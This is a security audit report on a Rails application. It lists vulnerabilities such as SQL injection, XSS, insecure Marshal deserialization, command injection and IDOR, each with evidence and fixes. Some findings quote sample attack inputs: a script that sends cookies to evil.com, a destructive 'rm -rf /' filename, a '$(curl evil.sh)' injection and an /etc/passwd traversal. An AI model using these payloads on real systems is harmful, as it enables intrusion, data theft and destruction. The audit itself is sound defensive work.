
## Dockerfile

### [LOW] Container runs as root
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application runs as `root` inside the container. If the Rails application is compromised (e.g., via RCE in a dependency or application bug), the attacker immediately has root privileges within the container, which increases impact — full access to any mounted volumes, host socket mounts (e.g., Docker socket), and easier container escape via kernel or runtime misconfigurations. Add a dedicated non-root user (e.g., `RUN useradd app && chown -R app /myapp` followed by `USER app`) after the dependency-installation steps.

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass via conditional `before_action` on attacker-controlled parameter
- **File**: `app/controllers/admin_controller.rb:3` (and `:75-77`)
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The admin authorization check (`administrative`) is only executed when `params[:admin_id] != "1"`. An attacker simply supplies `admin_id=1` in the request (e.g., `PATCH /admin/update_user?admin_id=1` or `DELETE /admin/delete_user?admin_id=1`) and the `administrative` filter is skipped entirely, allowing any authenticated (or unauthenticated, depending on the global filter chain) user to invoke privileged actions such as `update_user` and `delete_user`. Combined with the mass-assignment issue below, this yields a full privilege-escalation path: a regular user can set their own account to `admin` or destroy arbitrary accounts.

### [HIGH] Mass assignment allows granting admin privileges
- **File**: `app/controllers/admin_controller.rb:39-46`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: Request parameters are passed directly to `User#update` with no strong-parameter whitelisting. An attacker who can reach `update_user` (trivially, via the `admin_id=1` authorization bypass above) sends `user[admin]=true` (or any other sensitive attribute, e.g., `password`, `email`) and elevates any account to administrator or takes over another user's account by resetting their password.

### [HIGH] SQL injection via attacker-controlled column names in analytics
- **File**: `app/controllers/admin_controller.rb:13` (used at `:17`)
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
with
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The keys of the `field` parameter are fully attacker-controlled strings that are joined and passed into `Analytics.hits_by_ip`, where they are interpolated into the query's SELECT clause (e.g., `Analytics.select(fields)`). A request such as `field[*]=* FROM users;--` injects arbitrary SQL into the statement, enabling data exfiltration from any table or, depending on the adapter, stacked queries. `params[:ip]` is likewise passed unsanitized into the query and may be injectable as well.

### [MEDIUM] Sensitive user data exposed without authorization check
- **File**: `app/controllers/admin_controller.rb:3` (and `:27-31`)
- **CWE**: CWE-200
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: The `get_user` action is explicitly excluded from the `administrative` authorization filter, so any user can enumerate arbitrary accounts by ID (`GET /admin/get_user?admin_id=N`) and view the rendered user data, including whether the target is an administrator (`@admin_select`). This leaks account information and aids further attacks such as targeted privilege escalation or account takeover.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated access to all API endpoints (authentication bypass)
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
class Api::V1::MobileController < ApplicationController
  skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `authenticated` before_action, and no replacement authentication (token, API key, etc.) is performed anywhere in this controller. Any anonymous attacker can call `GET /api/v1/mobile/:id` and `GET /api/v1/mobile` and read arbitrary records from the application's models, completely bypassing the application's authentication layer.

### [CRITICAL] Arbitrary class instantiation via user-controlled `constantize` (unsafe reflection)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code ('Unsafe Reflection'))
- **Evidence**:
```
if params[:class]
  model = params[:class].classify.constantize
  respond_with model.find(params[:id]).to_json
end
...
  model = params[:class].classify.constantize
  respond_with model.all.to_json
```
- **Explanation**: The attacker fully controls which Ruby constant is resolved via `params[:class]`. `classify.constantize` will resolve any constant in the application namespace (e.g., `class=User`, `class=Admin::AuditLog`, or any other model/constant). Combined with the missing authentication above, an unauthenticated attacker can call `GET /api/v1/mobile?class=User` to dump **every user record** (`model.all.to_json`), including password hashes, tokens, and any other sensitive attributes, or fetch arbitrary records by ID. This is a direct mass-data-exfiltration and broken-access-control primitive. The class must be resolved against a strict whitelist (e.g., a permitted-models allowlist), never directly from request parameters.

### [MEDIUM] Ineffective access gate: `mobile_request?` filter never blocks requests
- **File**: `app/controllers/api/v1/mobile_controller.rb:4,26-32`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```
before_action :mobile_request?
...
def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: This method is registered as a `before_action`, but it only returns a boolean — it never calls `head :forbidden`, `render`, or `redirect_to`, so the return value does not halt the filter chain. Every request proceeds regardless of the result, making the "mobile-only" gate purely decorative. Even if it did halt, the check is trivially bypassable by spoofing the `User-Agent` header (e.g., `curl -A "android"`) or by setting `session[:mobile_param] = "1"`. Any access-control decision intended to be enforced here is not actually enforced.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled (protect_from_forgery commented out)
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: The CSRF token verification is commented out for every controller inheriting from `ApplicationController`. An attacker can craft a malicious page that silently submits forged requests (state-changing POSTs such as profile updates, fund transfers, admin actions) on behalf of any authenticated user who visits it, since the browser will attach the session/`auth_token` cookies and Rails will not reject the request for lacking a valid authenticity token.

### [MEDIUM] No-op sanitizer allows CSS injection / XSS
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a helper method and is intended to sanitize user-supplied CSS before it is rendered, but it returns the input completely unmodified. Any view that renders user-controlled CSS through this helper (e.g., font/style customization features) will output raw attacker-controlled markup/style content. An attacker can inject `expression()`, `url(javascript:...)`, or break out of the style context with `</style><script>...` to achieve stored/reflected XSS against other users, including admins.

### [MEDIUM] Mailer URL host taken from attacker-controlled Host header
- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-644 (Host header injection) / password-reset poisoning
- **Evidence**:
```
ActionMailer::Base.default_url_options[:protocol] = request.protocol
ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: The application sets a **global, persistent** `ActionMailer::Base.default_url_options[:host]` from the raw `Host` header of the incoming request. An attacker who sends a request with `Host: evil.example.com` poisons the mailer configuration for the whole process, so any email subsequently generated (password resets, notifications) contains links pointing to the attacker's domain. If a victim requests a password reset after such a request, the reset token is delivered inside a link to `evil.example.com`, letting the attacker capture the token and take over the account. The value should come from a trusted, server-side configuration value instead of request input.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file read via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is fully attacker-controlled and is passed directly to `send_file` without any sanitization or restriction to the intended upload directory. An attacker can request e.g. `/benefit_forms/download?name=../../../../../etc/passwd&type=File` (or `config/database.yml`, Rails credentials, `.env`) and download arbitrary files readable by the application process, including files containing secrets. There is also no visible ownership check, so any authenticated (or unauthenticated, depending on the app's filters) user can fetch files uploaded by other users by guessing/enumerating names.

### [HIGH] Unsafe constantization of user input — arbitrary class instantiation
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is converted to a constant and instantiated with the attacker-controlled `path` argument. An attacker can instantiate any class in the application (or loaded gems) with arbitrary constructor arguments. Depending on available classes this can lead to code execution (e.g. classes whose constructors perform IO/eval), denial of service, or object injection. Even benign-looking values like `File` or `StringIO` allow probing the filesystem. The constantization should be replaced with a strict allowlist (e.g. `{"pdf" => SomeSanitizerClass, ...}` lookup).

### [MEDIUM] Uploaded files stored in the web-server-served `public/` directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552 (Files or Directories Accessible to External Parties)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")...
```
- **Explanation**: User-uploaded benefit documents (PDFs, DOCX, images — typically sensitive personal/HR documents) are saved under `Rails.root/public/data`, which is served directly and unauthenticated by the web server/static file handler. Anyone who learns or guesses a filename (names are listed in the index view and derived from the original filename) can bypass the application's download flow and access other users' documents without any authorization check. Files should be stored outside `public/` (e.g. `storage/` or object storage) and served through an authorized controller action.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled input via `Marshal.load`
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is fully attacker-controlled and passed directly to `Marshal.load`. Deserializing untrusted data with `Marshal` allows arbitrary Ruby object instantiation, enabling remote code execution via well-known gadget chains (e.g., `ERB`/`Gem::Spec` payloads). An attacker can POST a crafted Base64-encoded Marshal payload to `reset_password` and execute arbitrary code on the server, without needing a valid reset token at all. Additionally, the deserialized object is trusted as an authenticated `User` record and its password is saved (line 9–10), so even without RCE an attacker can forge an object for any user id and reset their password.

### [HIGH] Weak, predictable, non-expiring password reset token
- **File**: `app/controllers/password_resets_controller.rb:47-50` (and validation at `52-62`)
- **CWE**: CWE-341 (Predictable Pseudorandom Number Generator) / CWE-327
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is simply the user's numeric ID concatenated with an unsalted MD5 hash of their email address. Both components are derivable by anyone who knows (or can guess) a user's ID and email — information commonly public. An attacker can compute a valid reset token for any account (e.g., `1-MD5("victim@example.com")`), call `confirm_token`, and then reset the victim's password via `reset_password`, leading to full account takeover. There is also no token expiry or single-use enforcement, so any previously issued token remains valid forever. Tokens should be cryptographically random (e.g., `SecureRandom.hex(32)`), stored hashed server-side, and expire after first use or a short TTL.

### [HIGH] Reflected XSS via `html_safe` on user-supplied email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `email` parameter is interpolated into the flash message and then explicitly marked `html_safe`, bypassing Rails' output escaping. When the flash message is rendered, injected JavaScript executes in the victim's browser. An attacker can send a victim a link such as `/send_forgot_password?email=<script>fetch('https://evil.com?c='+document.cookie)</script>` to steal sessions or perform actions as the victim. Note the success path at line 33 is safely escaped; only the `html_safe` call at line 36 is vulnerable.

### [LOW] Nil dereference on invalid token causes unhandled 500 error
- **File**: `app/controllers/password_resets_controller.rb:56-57`
- **CWE**: CWE-476
- **Evidence**:
```ruby
@user = User.find_by(id: $~[:user])
email = Digest::MD5.hexdigest(@user.email)
```
- **Explanation**: If the token's user ID portion does not correspond to an existing user, `find_by` returns `nil` and calling `.email` raises `NoMethodError`, producing an unhandled exception (500 response). While not directly exploitable for takeover, it allows an unauthenticated attacker to reliably trigger errors and may leak stack traces if verbose error pages are enabled in some environments.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference allows deletion of other users' pay records
- **File**: `app/controllers/pay_controller.rb:29-30`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up by its raw `params[:id]` without scoping to `current_user` (e.g. `current_user.pay.find_by_id`). Any authenticated user can delete any other user's direct-deposit record by iterating over IDs. This is a broken access control / IDOR issue that lets an attacker tamper with (destroy) other users' payroll data.

### [HIGH] Decryption oracle exposing sensitive data to any caller
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-200
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint decrypts an arbitrary attacker-supplied ciphertext value and returns the plaintext in the JSON response, with no authorization check tying the value to `current_user`. Any authenticated (or possibly unauthenticated, depending on the app's filters) user can feed it ciphertexts harvested from the database or other users' traffic and recover plaintext bank account numbers. It effectively turns the server into a decryption oracle for `Encryption.decrypt_sensitive_value`, defeating the purpose of encrypting bank account data at rest.

### [MEDIUM] Sensitive bank data returned unfiltered in JSON
- **File**: `app/controllers/pay_controller.rb:24`
- **CWE**: CWE-359
- **Evidence**:
```ruby
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes the full `Pay` record with no attribute filtering. If the model stores the bank account/routing numbers (even encrypted, given the existence of `decrypted_bank_acct_num`), they are exposed wholesale in the API response, making it trivial for an attacker with any session (e.g., XSS, stolen token) to combine this endpoint with the decryption endpoint above to obtain full bank account numbers. Sensitive fields should be explicitly excluded or masked in the serialized output.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via user-supplied `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (used at line 26)
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from the request and passed to `redirect_to` after successful login without any validation that it is a relative, same-origin path. An attacker can craft a phishing link such as `https://victim.com/login?url=https://evil.example.com/fake-login` (or a scheme-relative `//evil.example.com`). Because the redirect only happens after the user successfully authenticates, the victim is sent to the attacker-controlled site while believing they just logged into the legitimate application — a classic credential-harvesting/phishing vector that also abuses the site's trusted domain. The value should be validated (e.g., only allow paths matching `/\A\z/`-style local paths or use `url_for` with `only_path: true`).

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic regex on unauthenticated endpoint
- **File**: `app/controllers/tutorials_controller.rb`:23
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
  def redos_email
    email = params[:email]
    email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
    is_valid = email =~ email_pattern
```
- **Explanation**: The email pattern contains nested/ambiguous quantifiers (`([a-zA-Z0-9\-]+\.)+` combined with the trailing alternation) that cause catastrophic backtracking on crafted input such as a long run of `a.` characters that fails to match. Because the controller skips authentication (`skip_before_action :authenticated`, line 4), any anonymous attacker can repeatedly POST crafted `email` values to `/tutorials/redos_email`, consuming CPU on each request. Even with Rails 8's default `Regexp.timeout` of 1 second capping each match, an attacker can hold worker threads busy for ~1s per request and exhaust the server's thread/process pool, degrading or denying service to legitimate users.

### [HIGH] ReDoS via nested quantifiers `(a+)+` on unauthenticated endpoint
- **File**: `app/controllers/tutorials_controller.rb`:57
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
  def redos_username
    username = params[:username]
    username_pattern = /^(a+)+$/
    is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `^(a+)+$` is the canonical exponential-backtracking regex: input like `"a" * 30 + "!"` forces the engine to explore exponentially many ways to partition the string before failing. The endpoint is reachable without authentication (line 4 skips `:authenticated`), so an attacker can send many concurrent requests with such payloads. Even though `Regexp::TimeoutError` aborts each match after ~1 second (Rails 8 default), each request pins a worker thread for that duration, enabling trivial CPU/thread-pool exhaustion and denial of service.

### [MEDIUM] Authentication bypass for entire controller via skipped authentication filter
- **File**: `app/controllers/tutorials_controller.rb`:3-4
- **CWE**: CWE-288 (Authentication Bypass Using an Alternate Path) / CWE-862 (Missing Authorization)
- **Evidence**:
```
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: The controller-wide `skip_before_action :authenticated` disables session authentication for every action in this controller (`redos_email`, `redos_username`, `redos_email_safe`, `supply_chain`, `check_dependencies`), not just the tutorial landing page (`credentials`). Unauthenticated users can invoke all of these endpoints, including the ReDoS-susceptible validation endpoints above, amplifying their impact. `skip_before_action :has_info` also removes whatever protections/hardening that filter provides for these routes.

### [LOW] Internal error message disclosure to clients
- **File**: `app/controllers/tutorials_controller.rb`:188-189
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
      rescue => e
        render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: The blanket `rescue => e` catches every exception (including `StandardError` subclasses raised by internal failures) and returns `e.message` verbatim in the JSON response. Exception messages in Ruby frequently embed internal details — file paths, gem/class names, connection strings, or underlying driver errors — which an attacker can use for reconnaissance against the application.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into the SQL WHERE clause. An attacker (authenticated, since `update` is not skipped from `authenticated`) can send `user[id] = "' OR 1=1 --"` (or use UNION/stacked payloads depending on the adapter) to manipulate the query. This allows arbitrary SQL execution — bypassing the intended record lookup, extracting or tampering with any user's data (including password hashes), and in some database configurations executing destructive statements. The attacker-controlled value also selects *which* user record is updated, compounding the IDOR issue below.

### [HIGH] Broken access control (IDOR): any user can update any account, including admins
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639 (also CWE-862)
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the targeted `user.id` belongs to `current_user`. Any authenticated user can supply another user's `id` and overwrite that account's email, first/last name, and — via the `:admin` parameter permitted below — escalate privileges. Because an admin's account can be modified by a regular user, this leads to full account takeover and horizontal/vertical privilege escalation.

### [HIGH] Mass assignment via `permit!` allows privilege escalation on registration
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists *all* parameters, including `admin`. During `create`, an attacker can submit `user[admin]=true` in the signup request to create an account with administrator privileges from the very first request. It also permits setting `password_digest` or any other sensitive attribute directly, bypassing model validations/encapsulation.

### [MEDIUM] Admin flag updatable through the permitted `update` parameters
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `:admin` attribute is explicitly permitted in `user_params_without_password` and applied via `user.update(...)` in the `update` action. Combined with the missing ownership check, any authenticated user can send `user[admin]=true` to promote themselves (or the victim account they target) to administrator. Role/authorization attributes must never be assignable through user-supplied parameters.

### [MEDIUM] Password change without verification of current password
- **File**: `app/controllers/users_controller.rb:33-35`
- **CWE**: CWE-620
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: The password can be changed by supplying only the new password and its confirmation — the current password is never required. Together with the IDOR above, an attacker who can reach the `update` action for another user's `id` can silently reset that user's password and take over the account, with no knowledge of the existing credential.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — arbitrary user's work info accessible via `user_id` parameter
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The controller fetches the user record solely from the attacker-controlled `params[:user_id]` and never verifies that it matches the authenticated user (`current_user`). Any logged-in user can enumerate or guess other users' IDs (e.g., `GET /work_info?user_id=2`) and the corresponding view will render that victim's work information (salary, job title, etc.). The only guard is that the target must not be an admin — regular users are fully exposed to horizontal privilege escalation / information disclosure. The fix is to authorize access, e.g. `@user = current_user` or verify `params[:user_id].to_i == current_user.id` (or apply an authorization framework such as Pundit).

## app/models/benefits.rb

### [CRITICAL] OS command injection via unsanitized filename in shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is client-controlled (e.g., an attacker uploads a file named `; rm -rf / #` or `x$(curl evil.sh)o.dat`). It is interpolated unescaped into a string passed to `system()`, which spawns a shell. Because the filename is embedded twice (via `full_file_name` and directly), shell metacharacters such as `;`, `&&`, `$(...)`, or backticks allow arbitrary command execution on the server with the privileges of the Rails process. This is a direct remote code execution vector whenever `backup` is enabled.

### [HIGH] Path traversal / arbitrary file write via attacker-controlled filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` comes from the uploaded multipart part and is not sanitized or basename-restricted. A crafted filename such as `../../../../config/initializers/evil.rb` or `../../public/x.php` causes `File.open(..., "wb+")` to create or overwrite arbitrary files writable by the application user anywhere on the filesystem. Combined with the fact that the file content is also attacker-controlled, this enables overwriting application code/configuration (leading to RCE on restart), overwriting cron files, or corrupting critical system files. The `public/data` destination also means uploaded files are directly web-accessible, enabling storage of malicious content served by the app.

### [LOW] Insecure use of deprecated global constant and fragile platform detection
- **File**: `app/models/benefits.rb:22`
- **CWE**: CWE-1104
- **Evidence**:
```ruby
stream.reopen(RUBY_PLATFORM =~ /mswin/ ? "NUL:" : "/dev/null")
```
- **Explanation**: `RUBY_PLATFORM` is a frozen compile-time constant (deprecated in favor of `RUBY_PLATFORM`-independent `Gem::Platform.local` / `RbConfig`), and this is a code-robustness issue rather than an exploitable flaw; it is listed only because the redirect target selection could silently fail on non-standard platforms, causing the `silence_streams` wrapper around the command-injection sink to raise and leave streams redirected. Reported at LOW as it is primarily a correctness weakness adjacent to the command injection above.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-328 (Use of Weak Hash) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```ruby
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is fast and unsalted, so an attacker who obtains the database (via SQL injection, backup leak, etc.) can crack virtually all passwords within seconds using rainbow tables or GPU brute-forcing. Since MD5 digests of common passwords are widely published, even the 6-character minimum password policy combined with MD5 means nearly every account is recoverable. The same weak scheme is used at login (`user.password == Digest::MD5.hexdigest(password)`, line 45). Use a password-specific KDF such as bcrypt/argon2 (`has_secure_password` or `BCrypt::Password.create`).

### [MEDIUM] Account enumeration via exception messages in authentication
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```ruby
user = find_by_email(email)
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: `authenticate` raises a distinct, descriptive error when the email does not exist versus `"Incorrect Password!"` when it does. Any login endpoint that surfaces these errors lets an attacker enumerate valid registered email addresses (e.g., for phishing or credential-stuffing campaigns). Additionally, raising raw exceptions containing user-supplied input from the model can leak stack traces if unhandled. Return a generic "invalid credentials" failure for both cases.

### [LOW] Weak password length policy
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521 (Weak Password Requirements)
- **Evidence**:
```ruby
length: {within: 6..40},
```
- **Explanation**: A 6-character minimum allows trivially brute-forceable passwords. Combined with the fast unsalted MD5 hashing above, this dramatically increases the impact of any database compromise. NIST guidance recommends a minimum of 8+ characters with no composition rules but length-biased policies; enforce at least 8–12 characters.

## app/models/work_info.rb

### [HIGH] Hardcoded cryptographic key used for SSN encryption
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```ruby
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key is a global constant (`KEY`) baked into the application source rather than derived per-record or supplied via secure configuration. Anyone with access to the source code, a repository checkout, a packaged build, or a single leaked copy of the constant can decrypt every user's `encrypted_ssn` in the database. Because the same static key is shared across all records, compromise of the key (or of one `key_management` row containing the per-user IV, combined with the known constant) exposes the SSNs of the entire user base. Keys must be managed via a KMS/secret manager and never committed to source.

### [MEDIUM] AES-CBC encryption without integrity/authentication (malleable ciphertext, padding oracle)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```ruby
def decrypt_ssn
  aes = OpenSSL::Cipher.new(cipher_type)
  aes.decrypt
  aes.key = key[0..31]
  aes.iv = iv if iv != nil
  aes.update(self.encrypted_ssn) + aes.final
end
```
- **Explanation**: SSNs are encrypted with AES-256-CBC and no MAC (no `AES-GCM`, no HMAC over the ciphertext). CBC ciphertext is malleable: an attacker who can write to the `encrypted_ssn` column (e.g., via a separate SQL injection or mass-assignment issue) can perform bit-flipping to alter decrypted plaintext, and if the application surfaces decryption errors differently from success, a padding-oracle attack allows full plaintext recovery without knowing the key. Use an authenticated mode (AES-GCM) or encrypt-then-MAC.

### [MEDIUM] SSN encryption callback disabled — sensitive data stored in plaintext
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
#before_save :encrypt_ssn
```
- **Explanation**: The only hook that would encrypt the SSN before persistence is commented out, so `self.SSN` is saved to the database as cleartext while `encrypted_ssn` is never populated. Any SQL injection, backup leak, log exposure, or read-only SSRF/ORM dumping of the `work_infos` table yields every employee's full SSN directly. This is a failure to protect stored sensitive data (the `encrypt_ssn`/`decrypt_ssn` code path exists but is dead code).

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied data (set at registration/profile update). Calling `.html_safe` on it marks the raw string as trusted HTML, bypassing Rails' automatic ERB escaping. An attacker can register an account with a first name such as `<img src=x onerror=alert(document.cookie)>` or `<script>fetch('https://evil.example/?c='+document.cookie)</script>`. Every time that user (or, in multi-user views where the name is rendered, any victim viewing a page containing the name) loads the authenticated header, the payload executes in the victim's browser context. Impact includes session cookie theft, CSRF-token exfiltration, and unauthorized actions performed as the victim. The fix is to remove `.html_safe` and let ERB escape the value: `<%= current_user.first_name %>`.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```erb
<script>
  // support for multiple languages coming soon!
  try {
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
  } catch(err) {
    // Silently fail
  }
</script>
```
- **Explanation**: The fragment portion of the URL (`location.hash`) is fully attacker-controlled, is never sent to the server (so no server-side encoding/escaping applies), and is decoded then concatenated directly into an HTML string passed to `document.write()`. An attacker can craft a link such as `https://<host>/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` (URL-encoded as needed) and send it to a victim. When the victim opens it, the injected markup/script executes in the context of the login page origin, enabling cookie/session theft, credential harvesting via a fake login overlay, or redirection to a phishing page. Because the payload never transits the server, this DOM XSS also bypasses typical server-side output-encoding defenses and WAF rules. Fix by never injecting the hash into HTML — e.g., set `textContent` instead of `document.write`, or render the value via a safe templating path with proper encoding.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets (salt and IV) committed to source
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-798 / CWE-321
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The access-token salt and the encryption IV are hardcoded constants in the codebase. Anyone with access to the repository (source leaks, public repo, ex-employees, CI logs) obtains these values, allowing offline brute-forcing of salted token hashes and decryption/forgery of any data encrypted with this IV. Because the IV is fixed, ciphertexts become deterministic and vulnerable to pattern analysis (CWE-329). Additionally, `RG_IV` is 27 characters, which is not a valid 16-byte AES block IV, suggesting ad-hoc truncation/padding misuse. These values must be moved to environment variables/secret management and rotated, and a random per-encryption IV should be used.

## config/initializers/key.rb

